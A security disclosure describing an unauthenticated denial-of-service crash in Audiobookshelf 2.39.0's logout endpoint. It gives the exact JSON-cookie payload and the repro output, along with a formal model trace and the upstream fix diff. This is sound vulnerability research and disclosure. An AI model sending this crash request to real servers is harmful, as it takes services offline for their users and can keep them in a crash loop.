# Audiobookshelf 2.39.0 exits after an unauthenticated logout request with a JSON cookie

The official `ghcr.io/advplyr/audiobookshelf:2.39.0` Docker image (latest release, tag `v2.39.0`) has an unauthenticated `POST <basePath>/logout?allDevices=1` endpoint that crashes the whole Node.js server. `cookie-parser` decodes a cookie prefixed with `j:` into a JavaScript object, so `Cookie: refresh_token=j:{"a":1}` reaches Sequelize as an object query value. Sequelize throws `Invalid value { a: 1 }`, the async route rejects without a handler, and the server's process-wide `unhandledRejection` handler logs `FATAL` and calls `process.exit(1)`.

## The bug

In Audiobookshelf v2.39.0, `server/Auth.js:487-497` trusts the cookie value type and passes it to `TokenManager.invalidateAllSessionsForRefreshToken` whenever `?allDevices=1` is present:

```js
const refreshToken = req.cookies.refresh_token || req.headers['x-refresh-token']
const allDevices = req.query.allDevices === '1'
...
if (allDevices) {
  await this.tokenManager.invalidateAllSessionsForRefreshToken(refreshToken)
```

`cookie-parser` parses any cookie whose value begins with `j:` as JSON, so `refresh_token=j:{"a":1}` becomes the plain object `{ a: 1 }`. `server/auth/TokenManager.js:511-518` passes that object to Sequelize:

```js
const session = await Database.sessionModel.findOne({
  where: {
    [Op.or]: [{ refreshToken: refreshToken }, { lastRefreshToken: refreshToken }],
  },
});
```

Sequelize throws `Error: Invalid value { a: 1 }` from `sql-string.js:53`. The Express handler is `async` and does not catch the rejection. `server/Server.js:249-251` installs an `unhandledRejection` listener that logs `FATAL` and exits the process with status 1.

A fresh official `ghcr.io/advplyr/audiobookshelf:2.39.0` container (image digest `sha256:2a75a62a6f03133ec03a9464f925269fb97c9ccc2d044a469641d79297cf10ed`) was started on non-loopback `172.31.2.11:33226`. The server reported `serverVersion: "2.39.0"` and `isInit: false`, so no setup or credentials were needed. A control logout without `allDevices=1` returned HTTP 200 and stayed running; adding `?allDevices=1` produced a socket hang-up and the container exited with code 1:

```console
$ node audit/repro/audiobookshelf-logout-cookie-crash.mjs
image=ghcr.io/advplyr/audiobookshelf:2.39.0 id=sha256:2a75a62a6f03133ec03a9464f925269fb97c9ccc2d044a469641d79297cf10ed
container=tla-verify-audiobookshelf-1394185 listener=http://172.31.2.11:33226/audiobookshelf
statusBody={"app":"audiobookshelf","serverVersion":"2.39.0","isInit":false,"language":"en-us","authMethods":["local"],"authFormData":{"authLoginCustomMessage":""},"ConfigPath":"/config","MetadataPath":"/metadata"}
=== control: POST /logout without allDevices=1 and JSON-object cookie ===
controlStatus=200 body={"redirect_url":null}
controlState=running
=== exploit: POST /logout?allDevices=1 with JSON-object cookie ===
exploitStatus=null body="" error=ECONNRESET: socket hang up
exploitState=exited
exploitExitCode=1
fatalLog="[2026-12-18 20:59:14.511] ERROR: [TokenManager] Error invalidating refresh token: Invalid value { a: 1 }\n[2026-12-18 20:59:14.558] FATAL: [Server] Unhandled rejection: Error: Invalid value { a: 1 }\n  <rejected> Error: Invalid value { a: 1 }"
```

The latest upstream tag is still `v2.39.0`; upstream fixed the crash on `master` in commit `71f9e3e8a72e31963d4167a54a1969c8e2332fd8` (`Fix server crash on logout endpoint on invalid cookie`, 2026-12-14), after the v2.39.0 release. GitHub security advisories for `advplyr/audiobookshelf` and the latest OSV entries do not list this logout crash as of 2026-12-18.

CVSS 3.1 is **7.5** (`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H`). The attack requires network access to the Audiobookshelf HTTP listener and the deployment's base path (the official image tested served `/audiobookshelf`, so the route is `<basePath>/logout?allDevices=1`). It works before initialization, without authentication, and without user interaction. Impact is availability only: the Node.js process exits and drops active playback sessions and HTTP service. A supervisor that restarts the container can be driven into a crash loop by repeating the request; no code execution or file disclosure is claimed.

## The model

An unauthenticated logout request must not terminate the server process. The invariant: a process exit can only happen after the request is authenticated.

```ts
let serverStarted = false;
let requestAuthenticated = false;
let objectCookieReceived = false;
let allDevicesBranchTaken = false;
let queryRejected = false;
let processExited = false;

export function startServer(): void {
  if (serverStarted) return;
  serverStarted = true;
}

export function sendObjectCookie(): void {
  if (!serverStarted || objectCookieReceived) return;
  objectCookieReceived = true;
}

export function requestAllDevices(): void {
  if (!objectCookieReceived || allDevicesBranchTaken) return;
  allDevicesBranchTaken = true;
}

export function sequelizeRejectsObject(): void {
  if (!allDevicesBranchTaken || queryRejected) return;
  queryRejected = true;
}

export function unhandledRejectionExits(): void {
  if (!queryRejected || processExited) return;
  processExited = true;
}

export function unauthenticatedLogoutCannotExit(): boolean {
  return !processExited || requestAuthenticated;
}
```

## What TLA-ts found

```text
Error: Invariant unauthenticatedLogoutCannotExit is violated.

State 1: <Initial predicate>
/\ serverStarted = FALSE
/\ requestAuthenticated = FALSE
/\ objectCookieReceived = FALSE
/\ allDevicesBranchTaken = FALSE
/\ queryRejected = FALSE
/\ processExited = FALSE

State 2: <startServer()>
/\ serverStarted = TRUE
/\ requestAuthenticated = FALSE
/\ objectCookieReceived = FALSE
/\ allDevicesBranchTaken = FALSE
/\ queryRejected = FALSE
/\ processExited = FALSE

State 3: <sendObjectCookie()>
/\ serverStarted = TRUE
/\ requestAuthenticated = FALSE
/\ objectCookieReceived = TRUE
/\ allDevicesBranchTaken = FALSE
/\ queryRejected = FALSE
/\ processExited = FALSE

State 4: <requestAllDevices()>
/\ serverStarted = TRUE
/\ requestAuthenticated = FALSE
/\ objectCookieReceived = TRUE
/\ allDevicesBranchTaken = TRUE
/\ queryRejected = FALSE
/\ processExited = FALSE

State 5: <sequelizeRejectsObject()>
/\ serverStarted = TRUE
/\ requestAuthenticated = FALSE
/\ objectCookieReceived = TRUE
/\ allDevicesBranchTaken = TRUE
/\ queryRejected = TRUE
/\ processExited = FALSE

State 6: <unhandledRejectionExits()>
/\ serverStarted = TRUE
/\ requestAuthenticated = FALSE
/\ objectCookieReceived = TRUE
/\ allDevicesBranchTaken = TRUE
/\ queryRejected = TRUE
/\ processExited = TRUE
```

## The fix

Upstream validates that the refresh token is a string and catches database errors:

```diff
--- a/server/Auth.js
+++ b/server/Auth.js
@@ -484,8 +484,11 @@
      * Use ?allDevices=1 to destroy every session for this user instead of just the current one
      */
     router.post('/logout', async (req, res) => {
-      // Refresh token be alternatively be sent in the header
-      const refreshToken = req.cookies.refresh_token || req.headers['x-refresh-token']
+      // Refresh token can also be sent in the header.
+      // cookie-parser turns a "j:" cookie into an object, which must not be queried as a token.
+      const cookieToken = req.cookies.refresh_token
+      const headerToken = req.headers['x-refresh-token']
+      const refreshToken = typeof cookieToken === 'string' ? cookieToken : typeof headerToken === 'string' ? headerToken : null
       const allDevices = req.query.allDevices === '1'

       // Clear refresh token cookie
--- a/server/auth/TokenManager.js
+++ b/server/auth/TokenManager.js
@@ -509,15 +509,19 @@
    * @param {string} refreshToken
    */
   async invalidateAllSessionsForRefreshToken(refreshToken) {
-    if (!refreshToken) return
+    if (typeof refreshToken !== 'string' || !refreshToken) return

-    const session = await Database.sessionModel.findOne({
-      where: {
-        [Op.or]: [{ refreshToken: refreshToken }, { lastRefreshToken: refreshToken }]
-      }
-    })
-    if (!session) return
+    try {
+      const session = await Database.sessionModel.findOne({
+        where: {
+          [Op.or]: [{ refreshToken: refreshToken }, { lastRefreshToken: refreshToken }]
+        }
+      })
+      if (!session) return

-    const numDeleted = await Database.sessionModel.destroy({ where: { userId: session.userId } })
-    Logger.info(`[TokenManager] Invalidated all JWT sessions for user ${session.userId}, ${numDeleted} deleted`)
+      const numDeleted = await Database.sessionModel.destroy({ where: { userId: session.userId } })
+      Logger.info(`[TokenManager] Invalidated all JWT sessions for user ${session.userId}, ${numDeleted} deleted`)
+    } catch (error) {
+      Logger.error(`[TokenManager] Error invalidating all sessions for refresh token: ${error.message}`)
+    }
   }
```
